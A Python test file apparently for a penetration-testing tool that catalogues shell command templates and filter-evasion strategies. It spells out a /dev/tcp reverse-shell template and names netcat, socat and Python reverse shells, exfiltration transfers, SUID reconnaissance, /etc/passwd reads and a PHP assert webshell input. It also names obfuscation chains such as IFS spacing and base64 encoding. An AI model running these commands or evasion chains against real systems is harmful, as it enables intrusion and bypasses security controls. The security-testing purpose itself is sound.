from __future__ import annotations

import re

from bash_evasiv_tui.registry import Registry
from bash_evasiv_tui.templates import (
    PLACEHOLDERS,
    PLACEHOLDER_RE,
    TEMPLATE_CATEGORY_ORDER,
)
from bash_evasiv_tui.strategies import STRATEGIES


def test_template_catalog_meets_spec(registry: Registry) -> None:
    assert len(registry.templates) >= 30
    ids = {template.id for template in registry.templates}
    assert len(ids) == len(registry.templates)
    required = {
        "rev_bash_tcp", "rev_bash_c_tcp", "rev_nc_e", "rev_fifo_nc", "rev_socat",
        "rev_python3", "read_cat", "read_head", "read_tail", "read_less",
        "read_base64", "read_xxd_head", "xfer_curl_get", "xfer_wget_get",
        "xfer_nc_send", "xfer_b64_nc", "info_whoami", "info_id", "info_uname",
        "info_hostname", "info_ip_addr", "info_ifconfig", "info_os_release",
        "info_env", "info_ps_aux", "info_netstat", "info_ss", "info_ls_home",
        "info_suid", "info_crontab", "info_history", "exec_cmd", "exec_which",
        "exec_command_v", "exec_timeout", "exec_echo_bash",
    }
    assert required <= ids
    assert {template.category for template in registry.templates} == set(TEMPLATE_CATEGORY_ORDER)


def test_template_placeholders_are_valid_and_documented(registry: Registry) -> None:
    seen: set[str] = set()
    for template in registry.templates:
        found = PLACEHOLDER_RE.findall(template.command)
        assert set(found) <= set(PLACEHOLDERS), (template.id, found)
        seen.update(found)
    # All documented placeholder names are used by at least one template.
    assert set(PLACEHOLDERS) <= seen


def test_placeholder_required_templates(registry: Registry) -> None:
    rev = registry.template_by_id["rev_bash_tcp"]
    assert rev.command == "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1"
    assert rev.placeholders == ("LHOST", "LPORT")
    read = registry.template_by_id["read_cat"]
    assert read.command == "cat {FILE}"
    user = registry.template_by_id["info_getent_user"]
    assert user.placeholders == ("USER",)
    host = registry.template_by_id["info_ping"]
    assert host.placeholders == ("HOST",)
    assert not re.search(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", " ".join(t.command for t in registry.templates))


def test_strategy_catalog(registry: Registry) -> None:
    assert len(registry.strategies) >= 11
    ids = {strategy.id for strategy in registry.strategies}
    assert len(ids) == len(registry.strategies) == len(STRATEGIES)
    assert {
        "space_keyword", "no_quotes_no_space", "encoding_exec", "double_encoding",
        "wildcard_var_path", "short_length", "case_transform", "multi_shell",
        "no_semicolon_chain", "process_sub", "url_reverse", "php_increment",
    } <= ids
    for strategy in registry.strategies:
        assert strategy.name and strategy.description and strategy.suitable_for
        assert strategy.steps
        for step in strategy.steps:
            assert registry.get(step) is not None, (strategy.id, step)
        assert len(set(strategy.steps)) == len(strategy.steps), strategy.id


def test_required_strategy_chains(registry: Registry) -> None:
    assert registry.strategy_by_id["space_keyword"].steps == (
        "quote_single", "space_ifs_braces", "var_unset",
    )
    assert registry.strategy_by_id["encoding_exec"].steps == ("b64_basic",)
    assert registry.strategy_by_id["double_encoding"].steps == ("b64_double",)
    assert registry.strategy_by_id["wildcard_var_path"].steps == ("glob_qmark", "var_slice_path")
    assert registry.strategy_by_id["short_length"].steps == ("quote_single", "space_ifs_dollar9")
    assert registry.strategy_by_id["case_transform"].steps == (
        "tr_case_herestring", "var_concat_command",
    )
    assert registry.strategy_by_id["no_semicolon_chain"].steps == (
        "semicolon_to_newline", "separator_to_and", "subshell_wrap",
    )
    assert "bash_process_sub" in registry.strategy_by_id["process_sub"].steps
    assert registry.strategy_by_id["url_reverse"].steps == ("url_rev",)
    assert registry.strategy_by_id["php_increment"].steps == ("php_increment",)


def test_strategy_chains_are_applicable_to_a_demo_command(registry: Registry, pipeline) -> None:
    commands = {
        "no_semicolon_chain": "cat /etc/passwd; whoami",
        "brace_space": "cat /etc/passwd",
        "php_increment": "assert($_POST['_'])",
    }
    for strategy in registry.strategies:
        command = commands.get(strategy.id, "cat /etc/passwd")
        result = pipeline.run(command, strategy.steps, registry)
        assert result.ok, (strategy.id, result.error)
